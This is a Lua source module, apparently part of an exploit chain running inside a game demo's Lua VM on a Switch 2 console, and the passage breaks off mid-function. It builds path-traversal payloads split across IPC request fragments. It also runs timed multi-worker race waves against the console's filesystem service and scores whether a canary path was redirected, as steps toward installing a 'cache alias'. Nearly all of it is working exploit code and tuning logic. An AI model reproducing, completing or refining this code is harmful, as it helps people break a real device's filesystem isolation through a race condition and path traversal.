-- s2_wave.lua — Payload Configuration, Wave Analysis, Campaign Loop & Alias Installer
-- Target: Switch 2 (Ounce) — Nora 2 Demo (Artemis Lua 5.1 VM)
-- Split from s2_race.lua to stay under the 32,768-byte http.lua PUT /save upload cap.

local P  = require("s2_prim")
local FS = require("s2_fs")

local math_min   = math.min
local math_abs   = math.abs
local str_byte   = string.byte
local str_sub    = string.sub
local str_format = string.format

local W = {}

function W.attach(M)
    local function get_aim()
        local ok, aim = pcall(require, "s2_aim")
        if ok and type(aim) == "table" then return aim end
        return nil
    end

    -- Phase 2.3: shot verdict from a readback result (reference classifyShotVerdict).
    local function shot_verdict_of(rb)
        local aim = get_aim()
        if aim and type(aim.classify_shot_verdict) == "function" then
            return aim.classify_shot_verdict(rb)
        end
        if type(rb) ~= "table" then return "unreadable" end
        if rb.state == "aliased" then return "hit" end
        if rb.state == "original" and rb.miss == "total" then return "short" end
        if rb.state == "original" or rb.state == "displaced" then return "cross" end
        return "unreadable"
    end

    -- Phase 2.3: copy-step acceptance (reference copy acceptance + trigger canonical).
    -- Non-shot configs keep the v1.1.0 acceptance condition unchanged.
    function M.wave_copy_accepted(config, wres)
        if type(wres) ~= "table" then return false end
        local field_min = config.FIELD_MINIMUM_CACHE_HELD or 0x2600
        if not (wres.window and wres.preReleaseUsed and wres.preReleaseUsed >= field_min
                and #(wres.changedPaths or {}) == 0) then
            return false
        end
        if config.DET_SHOT == true then
            if _G.S2_SKIP_TRIGGER_CHECK == true then return true end
            local expected = config.EXPECTED_COPY_TRIGGER or 0x2eec02
            return wres.triggerCanonical == expected
        end
        return true
    end

    -- Phase 2.4: per-attempt copy counters (reference alias.mjs recordDoseDelivery /
    -- canary counters). doseWaves counts every analyzed wave whose guard plan has at
    -- least one guard; doseFullWaves counts those that carried the full dose.
    function M.new_copy_counters()
        return {
            waves = 0,
            stepsExpected = 0,
            stepsCompleted = 0,
            doseWaves = 0,
            doseFullWaves = 0,
            canaryFlipWaves = 0,
            canaryTypeFlipWaves = 0,
            canaryReadFailWaves = 0,
        }
    end

    function M.tally_copy_wave(counters, wres)
        if type(counters) ~= "table" or type(wres) ~= "table" then return counters end
        if wres.canaryFlipped == true then
            counters.canaryFlipWaves = counters.canaryFlipWaves + 1
        end
        if wres.canaryTypeChanged == true then
            counters.canaryTypeFlipWaves = counters.canaryTypeFlipWaves + 1
        end
        if wres.canaryReadFailed == true then
            counters.canaryReadFailWaves = counters.canaryReadFailWaves + 1
        end
        local dose = wres.dose
        local guard_count = (type(dose) == "table") and tonumber(dose.guardCount) or nil
        if guard_count and guard_count > 0 and guard_count == math.floor(guard_count) then
            counters.doseWaves = counters.doseWaves + 1
            local live = tonumber(dose.liveCount) or 0
            if live >= guard_count then
                counters.doseFullWaves = counters.doseFullWaves + 1
            end
        end
        return counters
    end

    -- ---------------------------------------------------------------------------
    -- 4. Payload & Profile Configuration + Wave Result Analysis
    -- ---------------------------------------------------------------------------
    function M.configure_profile(rt, setup, config, profile)
        local extent_total = setup.extentTotal
        local positive     = (profile == "positive")
        local fill_byte    = positive and 0x42 or 0x2F
        local payload      = {}
        for i = 1, extent_total do payload[i] = fill_byte end
        payload[extent_total] = 0

        local function write_into(text, off0)
            for i = 1, #text do
                payload[off0 + i] = str_byte(text, i)
            end
        end

        if positive then
            local m_off = config.MARKER_OFFSET
            local fs_step = config.POSITIVE_FILL_SEGMENT
            local pos = fs_step
            while pos < m_off do
                payload[pos + 1] = 0x2F
                pos = pos + fs_step + 1
            end
            write_into(setup.selectedDir, m_off)
            for i = m_off + #setup.selectedDir, config.EXTENT_SIZE - 1 do
                payload[i + 1] = 0x2F
            end
            write_into("/..\\", 0)
        elseif profile == "extent-absent" or profile == "extent-present" then
            write_into(setup.SCRATCH_DIR .. "/", 0)
            for i = 1, #setup.segments do
                write_into("/" .. setup.segments[i] .. "/", i * config.SLOT_SIZE)
            end
            local bname = (profile == "extent-absent") and "SPAN_ABSENT" or "SPAN_MARKER"
            write_into(bname, config.EXTENT_SIZE - #bname)
        else
            write_into("/../", 0)
        end

        local payload_str = P.bytes_to_str(payload)
        local slot_sz = config.SLOT_SIZE
        local p0 = str_sub(payload_str, 1, slot_sz)
        rt.wr(setup.triggerBuf, p0)

        local piece_idx = 1
        local at = slot_sz
        while at < #payload_str do
            local chunk = str_sub(payload_str, at + 1, math_min(at + slot_sz, #payload_str))
            local fbuf = setup.fragmentBufs[piece_idx]
            rt.wr(fbuf, chunk)
            local pkt = P.apply_context(P.packet(1002, "", {
                x = {{addr = fbuf, size = #chunk}}
            }), 3)
            setup.reqStrs[2 + piece_idx] = pkt
            rt.wr(setup.REQ[2 + piece_idx], pkt)
            piece_idx = piece_idx + 1
            at = at + slot_sz
        end
        return true
    end

    function M.configure_payload(rt, setup, config, tail_bytes)
        local m_off = config.MARKER_OFFSET
        local payload_str = "/..\\" .. string.rep("B", m_off - 4) .. P.bytes_to_str(tail_bytes) .. "\0"
        local slot_sz = config.SLOT_SIZE
        if config.DET_SHOT == true then
            -- Phase 2.3 (reference buildCopyPayloadPieces): pad the path to
            -- PAYLOAD_BYTES (0x42 fill) and send piece k from FRAGMENT_ROLES[k-1],
            -- so freed path slots no longer carry data.
            local target = tonumber(config.PAYLOAD_BYTES) or 0
            local fragment_roles = config.FRAGMENT_ROLES or {}
            local max_payload = slot_sz * (#fragment_roles + 1)
            if target <= 0 or (target % slot_sz) ~= 0 or #payload_str > target
                    or target > max_payload then
                return false
            end
            if #payload_str < target then
                payload_str = payload_str .. string.rep("B", target - #payload_str)
            end
            rt.wr(setup.triggerBuf, str_sub(payload_str, 1, slot_sz))
            local piece_idx = 1
            local at = slot_sz
            while at < #payload_str do
                local chunk = str_sub(payload_str, at + 1, at + slot_sz)
                local role = fragment_roles[piece_idx]
                if role == nil then return false end
                local fbuf = setup.fragmentBufs[piece_idx]
                if fbuf == nil then return false end
                rt.wr(fbuf, chunk)
                local pkt = P.apply_context(P.packet(1002, "", {
                    x = {{addr = fbuf, size = #chunk}}
                }), 3)
                setup.reqStrs[role + 1] = pkt
                rt.wr(setup.REQ[role + 1], pkt)
                piece_idx = piece_idx + 1
                at = at + slot_sz
            end
            return true
        end
        rt.wr(setup.triggerBuf, str_sub(payload_str, 1, slot_sz))

        local piece_idx = 1
        local at = slot_sz
        while at < #payload_str do
            local chunk = str_sub(payload_str, at + 1, math_min(at + slot_sz, #payload_str))
            local fbuf = setup.fragmentBufs[piece_idx]
            rt.wr(fbuf, chunk)
            local pkt = P.apply_context(P.packet(1002, "", {
                x = {{addr = fbuf, size = #chunk}}
            }), 3)
            setup.reqStrs[2 + piece_idx] = pkt
            rt.wr(setup.REQ[2 + piece_idx], pkt)
            piece_idx = piece_idx + 1
            at = at + slot_sz
        end
        return true
    end

    function M.analyze_wave(rt, fs, setup, config, profile, wave, group, create_pin_this_wave, state)
        local workers = setup.waveData.workers
        local gates   = setup.gates
        local REQ     = setup.REQ
        local role_direct = setup.waveData.roleDirect or {}
        local save_paths = setup.saveRolePaths or {}
        local det_shot = (config.DET_SHOT == true)
        local launched_ids = det_shot and config.WORKER_IDS or nil
        -- v1.3.7 candidate (_G.S2_WAVE_READ_BATCH): post-join result lookups
        -- are answered from one cached block read per worker instead of one
        -- rt.rd per lookup.  Same values; default path unchanged.
        local read_lr = M.read_logical_result
        if _G.S2_WAVE_READ_BATCH == true and type(M.new_logical_reader) == "function" then
            read_lr = M.new_logical_reader(rt)
        end
        local function each_role(fn)
            if launched_ids then
                for k = 1, #launched_ids do fn(launched_ids[k]) end
            else
                for i = 1, 13 do fn(i) end
            end
        end

        -- 1. Collect spans (det shot: only the launched roles have send_li >= 0)
        local spans = {}
        local span_by_name = {}
        each_role(function(i)
            local w = workers[i]
            if w.send_li and w.send_li >= 0 then
                local t_pre  = read_lr(rt, w, w.send_li - 1)
                local t_post = read_lr(rt, w, w.send_li + 1)
                if t_pre and t_post then
                    local s = {name = config.roleLabels[i], start = t_pre, ["end"] = t_post}
                    spans[#spans + 1] = s
                    span_by_name[s.name] = s
                end
            end
        end)
        local trig_span = span_by_name["trigger"]

        -- 2. Qualify overlap
        local shape_missing = {}
        local through_set = {}
        for _, r in ipairs(config.throughRoles) do through_set[r] = true end
        if trig_span then
            for _, rname in ipairs(config.overlapRoles) do
                local sp = span_by_name[rname]
                local ok = false
                if sp and sp.start < trig_span.start then
                    if through_set[rname] then
                        ok = (trig_span["end"] < sp["end"])
                    else
                        ok = (trig_span.start < sp["end"])
                    end
                end
                if not ok then shape_missing[#shape_missing + 1] = rname end
            end
        else
            for _, rname in ipairs(config.overlapRoles) do shape_missing[#shape_missing + 1] = rname end
        end
        local overlap_expected = #config.overlapRoles
        local expected_workers = det_shot and #(config.WORKER_IDS or {}) or 13
        local shape_count = overlap_expected - #shape_missing
        local hole_span   = span_by_name["bottleneck"]
        -- Tightest guard: the guard/filler-labelled span with the largest start
        -- (reference qualifyOverlap; det shot has up to four guards).
        local margin_span = nil
        if det_shot then
            for _, sp in ipairs(spans) do
                if str_sub(sp.name, 1, 5) == "guard" or str_sub(sp.name, 1, 6) == "filler" then
                    if margin_span == nil or sp.start > margin_span.start then
                        margin_span = sp
                    end
                end
            end
        else
            margin_span = span_by_name["guard1"]
        end
        local margin_us   = (hole_span and margin_span) and rt.ticks_to_us(hole_span["end"] - margin_span.start) or nil
        if det_shot and margin_us ~= nil and math_abs(margin_us) > 1000000 then
            margin_us = nil
        end

        -- 3. Guard flags
        local scv = rt.rd_u32(gates.sampledCompleted)
        local sev = rt.rd_u32(gates.sampledEarlyHole)
        local ssv = rt.rd_u32(gates.spacingDecision)
        local trigger_aborted = (scv ~= 0 or sev ~= 0 or ssv ~= 0)

        local protected_ids = (det_shot and config.PROTECTED_ROLES)
            or {0, 2, 3, 4, 5, 6, 7, 8, 10, 11}
        local protected_expected = #protected_ids
        local protected_done = 0
        if _G.S2_WAVE_READ_BATCH == true then
            -- v1.3.7 candidate: one rt.rd covers every protected role flag
            -- (bytes 0..max_rid at roleDoneFlags); same bytes as the loop.
            local max_rid = 0
            for _, rid in ipairs(protected_ids) do
                if rid > max_rid then max_rid = rid end
            end
            local flags = rt.rd(gates.roleDoneFlags, max_rid + 1)
            for _, rid in ipairs(protected_ids) do
                if (str_byte(flags, rid + 1) or 0) ~= 0 then
                    protected_done = protected_done + 1
                end
            end
        else
            for _, rid in ipairs(protected_ids) do
                if rt.rd_u8(gates.roleDoneFlags + rid) ~= 0 then
                    protected_done = protected_done + 1
                end
            end
        end

        -- 4. Pin, clear, pre-release replies on W9 (workers[10])
        local w9 = workers[10]
        local pin_send_rc   = read_lr(rt, w9, setup.waveData.pinLogicalIdx)
        local clear_send_rc = read_lr(rt, w9, setup.waveData.clearLogicalIdx)
        local pre_send_rc   = read_lr(rt, w9, setup.waveData.preLogicalIdx)

        local pin_reply = (pin_send_rc == 0)
            and P.parse_response(rt.rd(setup.pinPkt, 256))
            or {result = 0xFFFFFFFF, moves = {}, copies = {}}
        local pin_shape_ok = (pin_reply.result == 0) and
            (not create_pin_this_wave or (#pin_reply.copies == 0 and #pin_reply.moves == 1))
        if create_pin_this_wave and pin_shape_ok then
            state.pinHandle = pin_reply.moves[1]
            setup.handles.pinHandle = state.pinHandle
        elseif create_pin_this_wave and not pin_shape_ok then
            for _, h in ipairs(pin_reply.moves) do rt.close_handle(h) end
            for _, h in ipairs(pin_reply.copies) do rt.close_handle(h) end
        end

        local clear_reply = (clear_send_rc == 0)
            and P.parse_response(rt.rd(setup.clearPkt, 256))
            or {result = 0xFFFFFFFF}
        local pre_reply = (pre_send_rc == 0)
            and P.parse_response(rt.rd(setup.prePkt, 256))
            or {result = 0xFFFFFFFF}

        local pre_stats5 = nil
        if pre_reply.result == 0 and #pre_reply.data >= 48 then
            pre_stats5 = P.u64(pre_reply.data, 5 * 8)
        end
        local after_stats = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
        local pre_release_used = (group.held and pre_stats5) and (group.held[6] - pre_stats5) or nil

        local pin_persistent_bytes = (create_pin_this_wave and after_stats and group.before)
            and (group.before[6] - after_stats[6]) or 0
        if create_pin_this_wave and not config.PINNING_ALLOCATION_BYTES then
            if pin_persistent_bytes >= 0x400 and pin_persistent_bytes <= 0x40000 then
                config.PINNING_ALLOCATION_BYTES = pin_persistent_bytes
            end
        end
        local expected_pin_bytes = config.PINNING_ALLOCATION_BYTES or 7440
        local pin_cost_ok = (not create_pin_this_wave) or (pin_persistent_bytes == expected_pin_bytes)
        local restored = false
        if after_stats and group.before then
            local diff = math_abs(after_stats[6] + (create_pin_this_wave and expected_pin_bytes or 0) - group.before[6])
            restored = (diff <= config.HEAP_JITTER_BYTES)
        end

        -- 5. Role send codes & CMIF results
        local send_codes = {}
        local transport_ok = 0
        each_role(function(i)
            local sc = read_lr(rt, workers[i], workers[i].send_li)
            send_codes[i] = sc
            if role_direct[i] then
                if sc ~= nil then transport_ok = transport_ok + 1 end
            elseif sc == 0 then
                transport_ok = transport_ok + 1
            end
        end)

        local function result_at(idx1)
            if send_codes[idx1] ~= 0 then return 0xFFFFFFFF, nil end
            local rep = P.parse_response(rt.rd(REQ[idx1], 256))
            return rep.result, rep
        end

        local function direct_result(idx1)
            local v = send_codes[idx1]
            if v == nil then return 0xFFFFFFFF end
            return v
        end

        local commit_res = role_direct[1] and direct_result(1) or (result_at(1))
        local read_res, read_rep = result_at(2)
        local tail_ok    = true
        local tail_roles = det_shot and {} or {2, 3, 4, 5}
        if det_shot then
            for _, r in ipairs(config.FRAGMENT_ROLES or {}) do tail_roles[#tail_roles + 1] = r end
            for _, r in ipairs(config.SPARE_PATH_ROLES or {}) do tail_roles[#tail_roles + 1] = r end
        end
        for _, role in ipairs(tail_roles) do
            local tr = result_at(role + 1)
            if tr == 0xFFFFFFFF or (tr % 0x400000) ~= 0x00320002 then tail_ok = false end
        end
        local canary_res
        local canary_type = -1
        if role_direct[7] then
            canary_res = direct_result(7)
            if canary_res == 0 and save_paths.canary_out then
                canary_type = rt.rd_u32(save_paths.canary_out)
            end
        else
            local canary_rep
            canary_res, canary_rep = result_at(7)
            if canary_res == 0 and canary_rep and #canary_rep.data >= 4 then
                canary_type = P.u32(canary_rep.data, 0)
            end
        end
        local filler0_res = role_direct[8] and direct_result(8) or (result_at(8))
        local filler1_res = role_direct[9] and direct_result(9) or (result_at(9))
        local guard0_res  = role_direct[11] and direct_result(11) or (result_at(11))
        local guard1_res  = role_direct[12] and direct_result(12) or (result_at(12))
        local trigger_res
        local trigger_type = -1
        if role_direct[13] then
            trigger_res = direct_result(13)
            if trigger_res == 0 and save_paths.trigger_out then
                trigger_type = rt.rd_u32(save_paths.trigger_out)
            end
        else
            local trigger_rep
            trigger_res, trigger_rep = result_at(13)
            if trigger_res == 0 and trigger_rep and #trigger_rep.data >= 4 then
                trigger_type = P.u32(trigger_rep.data, 0)
            end
        end

        local skip_health = (_G.S2_SKIP_ALIAS_HEALTH == true)
            and (str_sub(profile, 1, 5) == "cache")
        local post_healthy = true
        if not skip_health then
            local health = fs.ipc_get_entry_type(setup.handles.savedHandle, setup.canaryPath)
            post_healthy = (health.transport == 0 and health.result == 0 and health.type == 1)
        end

        -- Pin window check
        local canary_start = read_lr(rt, workers[7], workers[7].send_li - 1)
        local canary_end   = read_lr(rt, workers[7], workers[7].send_li + 1)
        local pin_start    = read_lr(rt, w9, setup.waveData.pinLogicalIdx - 1)
        local pin_end      = read_lr(rt, w9, setup.waveData.pinLogicalIdx + 1)
        local pin_window_ok = true
        if create_pin_this_wave then
            pin_window_ok = (canary_start ~= nil and canary_end ~= nil and pin_start ~= nil and pin_end ~= nil and
                             canary_start < pin_start and pin_end < canary_end)
            state.pinFirstWaveQualified = (pin_shape_ok and pin_window_ok and pin_cost_ok and restored)
        end

        local changed_paths = {}
        local paths_expected
        local is_pos_profile = (profile == "positive" or str_sub(profile, 1, 5) == "cache")
        if det_shot then
            -- Reference analyzeWave: fillers are rename slots 7/8 not used as guards,
            -- guards are GUARD_ROLES; guards must answer 0x202 strictly.
            local guard_set = {}
            for _, r in ipairs(config.GUARD_ROLES or {}) do guard_set[r] = true end
            local filler_roles = {}
            for _, r in ipairs({7, 8}) do
                if not guard_set[r] then filler_roles[#filler_roles + 1] = r end
            end
            if canary_res ~= 0 or canary_type ~= 1 then changed_paths[#changed_paths + 1] = "canary" end
            paths_expected = true
            local is_cache_profile = (str_sub(profile, 1, 5) == "cache")
            for _, r in ipairs(filler_roles) do
                local c = result_at(r + 1) % 0x400000
                if c ~= 0x202 then changed_paths[#changed_paths + 1] = config.roleLabels[r + 1] end
                if not (c == 0x202 or (is_cache_profile and c == 0x2EEA02)) then paths_expected = false end
            end
            for _, r in ipairs(config.GUARD_ROLES or {}) do
                local c = result_at(r + 1) % 0x400000
                if c ~= 0x202 then changed_paths[#changed_paths + 1] = config.roleLabels[r + 1] end
                if c ~= 0x202 then paths_expected = false end
            end
        else
            if canary_res ~= 0 or canary_type ~= 1 then changed_paths[#changed_paths + 1] = "canary" end
            if (filler0_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "filler0" end
            if (filler1_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "filler1" end
            if (guard0_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "guard0" end
            if (guard1_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "guard1" end
            local function filler_ok(r)
                local c = r % 0x400000
                return c == 0x202 or (is_pos_profile and c == 0x2EEA02)
            end
            paths_expected = filler_ok(filler0_res) and filler_ok(filler1_res) and
                             ((guard0_res % 0x400000) == 0x202) and ((guard1_res % 0x400000) == 0x202)
        end

        local release_sent = (send_codes[10] == 0)
        local window_ok = (group.reserved == 59 and #group.failures == 0 and group.outer ~= 0 and
                           wave.done == expected_workers and transport_ok == expected_workers and
                           wave.joined == expected_workers and
                           protected_done == protected_expected and release_sent and
                           wave.signalResult == 0 and
                           trig_span ~= nil and shape_count == overlap_expected and
                           margin_us ~= nil and margin_us >= 300 and
                           not trigger_aborted and tail_ok and commit_res == 0 and read_res == 0 and
                           paths_expected and pin_shape_ok and clear_reply.result == 0 and
                           pre_reply.result == 0 and restored and pin_cost_ok and
                           (not create_pin_this_wave or pin_window_ok) and state.pinFirstWaveQualified and
                           pre_release_used ~= nil and pre_release_used >= config.WINDOW_MINIMUM_CACHE_HELD)

        -- A pin created in a wave that did not qualify the pin window must not
        -- poison every later wave: close it and let the next wave create a
        -- fresh pin handle.  Previously state.pinHandle stayed non-zero while
        -- state.pinFirstWaveQualified stayed false, so every retry passed
        -- create_pin=false and could never become win=true again.
        if create_pin_this_wave and not state.pinFirstWaveQualified and state.pinHandle ~= 0 then
            rt.close_handle(state.pinHandle)
            state.pinHandle = 0
            setup.handles.pinHandle = 0
        end

        local selected_marker = (trigger_res == 0 and trigger_type == 1)
        local observed_redirect = (canary_res == 0 and canary_type == 0 and #changed_paths == 1 and changed_paths[1] == "canary")
        local trigger_canonical = trigger_res % 0x400000

        -- Extract role timings relative to trigger start for auto-retuning
        local role_timings = {}
        if trig_span then
            for _, sp in ipairs(spans) do
                role_timings[sp.name] = {
                    relStartUs = rt.ticks_to_us(sp.start - trig_span.start),
                    relEndUs   = rt.ticks_to_us(sp["end"] - trig_span.start),
                    durationUs = rt.ticks_to_us(sp["end"] - sp.start)
                }
            end
        end

        local dose = nil
        if det_shot then
            local ok_aim, aim_mod = pcall(require, "s2_aim")
            if ok_aim and type(aim_mod) == "table" and type(aim_mod.describe_dose) == "function" then
                local guard_labels = {}
                for k, r in ipairs(config.GUARD_ROLES or {}) do
                    guard_labels[k] = config.roleLabels[r + 1]
                end
                dose = aim_mod.describe_dose({roleTimings = role_timings, guardLabels = guard_labels})
            end
        end

        local canary_flipped = (canary_res ~= 0) or (canary_type ~= 1)
        local canary_type_changed = (canary_res == 0) and (canary_type ~= 1)
        local canary_read_failed = (canary_res ~= 0)

        local rejections = {}
        if shape_count ~= overlap_expected then
            rejections[#rejections + 1] = "shape-" .. tostring(overlap_expected)
        end
        if not margin_us or margin_us < 300 then rejections[#rejections + 1] = "margin>=300" end
        if trigger_aborted then rejections[#rejections + 1] = "no-abort" end
        if not pre_release_used or pre_release_used < config.WINDOW_MINIMUM_CACHE_HELD then
            rejections[#rejections + 1] = "pre-release"
        end
        -- Phase 2.4 diagnostics: name the silent gates when the four logged
        -- rejection tags are empty (shot profile only; v1.1.0 logs unchanged).
        if det_shot and not window_ok and #rejections == 0 then
            if group.reserved ~= 59 or #(group.failures or {}) > 0 or group.outer == 0 then
                rejections[#rejections + 1] = "q-group"
            end
            if wave.done ~= expected_workers then rejections[#rejections + 1] = "q-done" end
            if transport_ok ~= expected_workers then rejections[#rejections + 1] = "q-transport" end
            if wave.joined ~= expected_workers then rejections[#rejections + 1] = "q-joined" end
            if protected_done ~= protected_expected then rejections[#rejections + 1] = "q-protected" end
            if not release_sent then rejections[#rejections + 1] = "q-release" end
            if wave.signalResult ~= 0 then rejections[#rejections + 1] = "q-signal" end
            if trig_span == nil then rejections[#rejections + 1] = "q-trigspan" end
            if not tail_ok then rejections[#rejections + 1] = "q-tail" end
            if commit_res ~= 0 then rejections[#rejections + 1] = "q-commit" end
            if read_res ~= 0 then rejections[#rejections + 1] = "q-read" end
            if not paths_expected then rejections[#rejections + 1] = "q-paths" end
            if not pin_shape_ok then rejections[#rejections + 1] = "q-pinshape" end
            if clear_reply.result ~= 0 then rejections[#rejections + 1] = "q-clear" end
            if pre_reply.result ~= 0 then rejections[#rejections + 1] = "q-pre" end
            if not restored then rejections[#rejections + 1] = "q-restore" end
            if not pin_cost_ok then rejections[#rejections + 1] = "q-pincost" end
            if create_pin_this_wave and not pin_window_ok then rejections[#rejections + 1] = "q-pinwin" end
            if not state.pinFirstWaveQualified then rejections[#rejections + 1] = "q-pinqual" end
        end

        return {
            window                 = window_ok,
            commitResult           = commit_res,
            shape                  = shape_count,
            overlapCount           = overlap_expected,
            expectedWorkers        = expected_workers,
            shapeMissing           = shape_missing,
            marginUs               = margin_us,
            marginSpan             = margin_span and margin_span.name or nil,
            dose                   = dose,
            rejections             = rejections,
            roleTimings            = role_timings,
            preReleaseUsed         = pre_release_used,
            canaryResult           = canary_res,
            canaryType             = canary_type,
            canaryFlipped          = canary_flipped,
            canaryTypeChanged      = canary_type_changed,
            canaryReadFailed       = canary_read_failed,
            triggerResult          = trigger_res,
            triggerCanonical       = trigger_canonical,
            triggerAborted         = trigger_aborted,
            changedPaths           = changed_paths,
            releaseWasSent         = release_sent,
            postHealthy            = post_healthy,
            canaryRedirect         = (profile == "positive" and window_ok and observed_redirect and post_healthy),
            extentQualified        = (profile == "extent-present" and window_ok and selected_marker and canary_res == 0 and canary_type == 1 and post_healthy),
            negativeControl        = (profile == "negative" and window_ok and not trigger_aborted and trigger_canonical == 0x2EEC02 and canary_res == 0 and canary_type == 1 and post_healthy),
            abortControl           = (trigger_aborted and scv == 1 and trigger_canonical == setup.abortControlCanonical and canary_res == 0 and canary_type == 1 and post_healthy),
            abortHoleControl       = (trigger_aborted and sev == 1 and ssv == 1 and trigger_canonical == setup.abortControlCanonical and canary_res == 0 and canary_type == 1 and post_healthy),
        }
    end

    -- ---------------------------------------------------------------------------
    -- 5. Control & Positive Canary Wave Loop + 7-Step Cache Alias Installation
    -- ---------------------------------------------------------------------------
    function M.run_control_wave_loop(rt, fs, setup, config, log_fn, should_stop)
        local function log(msg) if log_fn then log_fn(msg) end end
        local t_loop0 = rt.now_ms()

        local dirty_write_buf = rt.alloc_page(config.DIRTY_FILE_SIZE + 0x2000)
        rt.memset(dirty_write_buf, 0x66, config.DIRTY_FILE_SIZE)
        local dirty_write_pkt = rt.alloc_page(0x2000)

        local state = {
            pinHandle             = setup.handles.pinHandle or 0,
            pinFirstWaveQualified = false,
            canaryQualified       = false,
            workerStateSafe       = true,
            wavesStarted          = 0,
            wavesJoined           = 0,
            waveRecords           = {},
            positiveRecords       = {},
            positiveWindows       = 0,
        }
        local next_profile = "abort-control"

        -- Phase 2.2 (_G.S2_DET_WAVE): install the pin in a 3-worker mini wave
        -- (roles 0/6/9 = commit/canary/release) before the campaign; the campaign
        -- then reuses the handle (create_pin=false, cmd 1009 probes).
        if config.DET_WAVE == true then
            local pin_res = M.run_pin_mini_phase(rt, fs, setup, config, state, dirty_write_buf,
                dirty_write_pkt, log, should_stop)
            state.pinPhase = pin_res
            state.pinWaves = pin_res.pinWaves or 0
            if not pin_res.ok then
                local reason = pin_res.failureReason or "pin-not-qualified"
                state.pinFailureReason = reason
                state.canaryQualified = false
                state.waveLoopMs = rt.now_ms() - t_loop0
                if reason ~= "stopped-by-user" then
                    log(str_format("PIN: phase failed (%s); campaign skipped", tostring(reason)))
                end
                log(str_format("T2 CAMPAIGN total_ms=%d waves=%d canary=false pin=failed",
                    state.waveLoopMs, state.wavesStarted))
                state.dirtyWriteBuf = dirty_write_buf
                state.dirtyWritePkt = dirty_write_pkt
                return state
            end
            log(str_format("PIN: qualified handle=0x%x waves=%d; campaign reuses pin",
                state.pinHandle or 0, state.pinWaves or 0))
        end

        -- Phase 2.3: the deterministic shot wave replaces the five control waves;
        -- the pin mini wave above already proved the canary flip path.
        if config.DET_WAVE == true and config.DET_SHOT == true then
            state.canaryQualified = true
            state.campaignSkipped = true
            state.pinFirstWaveQualified = true
            state.waveLoopMs = rt.now_ms() - t_loop0
            log(str_format("T2 CAMPAIGN total_ms=%d waves=0 canary=det-shot rung=%d aim=0x%x guards=%d payload=0x%x workers=%d burst=%d",
                state.waveLoopMs, config.SHOT_RUNG or 0, config.MARKER_OFFSET or 0,
                #(config.GUARD_ROLES or {}), config.PAYLOAD_BYTES or 0,
                #(config.WORKER_IDS or {}), config.CLASS_PAGE_BURST_PAGES or 0))
            state.dirtyWriteBuf = dirty_write_buf
            state.dirtyWritePkt = dirty_write_pkt
            return state
        end

        for attempt = 1, config.MAX_CONTROL_WAVES do
            if should_stop and should_stop() then break end
            if state.canaryQualified then break end
            local profile = next_profile
            local t_w0 = rt.now_ms()

            if not fs.write_dirty_data(setup.handles.savedHandle, setup.dirtyFilePath,
                    config.DIRTY_FILE_SIZE, dirty_write_buf, dirty_write_pkt) then
                log(str_format("FAIL: W%02d dirty write", attempt))
                break
            end
            local t_w1 = rt.now_ms()

            M.reset_wave_state(rt, setup)
            if profile == "abort-control" then rt.wr_u32(setup.gates.completedFlag, 1) end
            if profile == "abort-hole-control" then
                rt.wr_u32(setup.gates.spacingPreset, 1)
                rt.wr_u32(setup.gates.bottleneckFinished, 1)
            end
            M.configure_profile(rt, setup, config, profile)

            local group = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
            if not group.ok then
                log(str_format("FAIL: W%02d reservation (%s)", attempt, tostring(group.error)))
                break
            end
            local t_w1b = rt.now_ms()

            rt.wr(setup.REQ[10], P.domain_close_object(group.outer))
            rt.wr_u32(setup.gates.groupSessionSlot, group.session)
            local is_extent = (profile == "extent-absent" or profile == "extent-present")
            rt.wr_u32(setup.gates.triggerHandleSlot, is_extent and setup.handles.extentTriggerHandle or setup.handles.triggerHandle)

            local create_pin = (state.pinHandle == 0)
            rt.wr(setup.pinPkt, create_pin and setup.pinStr200 or setup.pinStr1009)
            local t_w2 = rt.now_ms()

            local wave = M.execute_wave(rt, setup)
            if wave.created < 13 or wave.joined < 13 then
                fs.close_reservation_group(group, true, setup.pktBuf)
                state.workerStateSafe = wave.workerStateSafe
                log(str_format("FAIL: W%02d workers=%d/13 joined=%d/13", attempt, wave.created, wave.joined))
                break
            end
            state.wavesStarted = state.wavesStarted + 1
            state.wavesJoined  = state.wavesJoined + 1
            local t_w3 = rt.now_ms()

            local wres = M.analyze_wave(rt, fs, setup, config, profile, wave, group, create_pin, state)
            local t_w4 = rt.now_ms()
            fs.close_reservation_group(group, not wres.releaseWasSent, setup.pktBuf)
            local t_w5 = rt.now_ms()

            local rec = {
                wave = attempt, profile = profile, window = wres.window, shape = wres.shape,
                shapeMissing = wres.shapeMissing, marginUs = wres.marginUs,
                rejections = wres.rejections, roleTimings = wres.roleTimings,
            }
            state.waveRecords[#state.waveRecords + 1] = rec
            if profile == "positive" then
                state.positiveRecords[#state.positiveRecords + 1] = rec
                if wres.window then state.positiveWindows = state.positiveWindows + 1 end
            end

            log(str_format("Wave %02d [%s] win=%s shape=%d/10 margin=%s can=%d ms=%d(d=%d g=%d gw=%d x=%d a=%d c=%d) xs=%s",
                attempt, profile, tostring(wres.window), wres.shape,
                wres.marginUs and str_format("%.0fus", wres.marginUs) or "NA", wres.canaryType,
                t_w5 - t_w0, t_w1 - t_w0, t_w1b - t_w1, t_w2 - t_w1b, t_w3 - t_w2, t_w4 - t_w3, t_w5 - t_w4,
                (wave.timing and str_format("c=%d s20=%d s30=%d p=%d j=%d", wave.timing.create,
                    wave.timing.settle, wave.timing.sleep30, wave.timing.poll, wave.timing.join)) or "na"))
            if profile == "positive" then
                local changed = table.concat(wres.changedPaths or {}, ",")
                log(str_format("POSITIVE: wave=%d canRes=0x%x canType=%d trigRes=0x%x trigCanon=0x%x preUsed=%s chg=[%s] pinQ=%s redir=%s",
                    attempt, wres.canaryResult or 0xFFFFFFFF, wres.canaryType or -1,
                    wres.triggerResult or 0xFFFFFFFF, wres.triggerCanonical or 0,
                    tostring(wres.preReleaseUsed), changed,
                    tostring(state.pinFirstWaveQualified), tostring(wres.canaryRedirect)))
            end

            if profile == "abort-control" then
                if state.pinFirstWaveQualified and wres.abortControl then
                    next_profile = "abort-hole-control"
                else
                    if state.pinHandle ~= 0 then
                        rt.close_handle(state.pinHandle)
                        state.pinHandle, setup.handles.pinHandle = 0, 0
                    end
                    next_profile = "abort-control"
                end
